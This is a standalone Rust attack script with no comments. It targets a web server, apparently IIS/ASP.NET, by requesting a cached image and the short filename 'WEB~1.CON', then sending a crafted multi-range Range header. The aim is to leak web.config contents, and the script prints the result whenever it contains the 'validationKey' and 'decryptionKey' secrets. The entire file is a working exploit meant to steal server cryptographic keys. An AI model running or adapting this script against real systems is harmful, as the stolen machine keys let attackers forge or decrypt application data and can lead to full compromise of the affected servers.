use reqwest::header::RANGE;

fn main() {
    let origin = std::env::args().nth(1).unwrap();
    let vehicle = format!("{}/assets/logo.png", origin.trim_end_matches('/'));
    let client = reqwest::blocking::Client::builder().http2_prior_knowledge().build().unwrap();
    let _ = client.get(&vehicle).send().unwrap();
    let cached = client.get(&vehicle).send().unwrap().bytes().unwrap();
    let _ = client.get(format!("{}/WEB~1.CON", origin.trim_end_matches('/'))).send();
    let _ = client.get(format!("{}/WEB~1.CON", origin.trim_end_matches('/'))).send();
    let range = format!("bytes={}-,{}-", cached.len(), 2048);
    let leaked = client.get(&vehicle).header(RANGE, range).send().unwrap().text().unwrap();
    if leaked.contains("validationKey") && leaked.contains("decryptionKey") {
        println!("{}", leaked);
    }
}
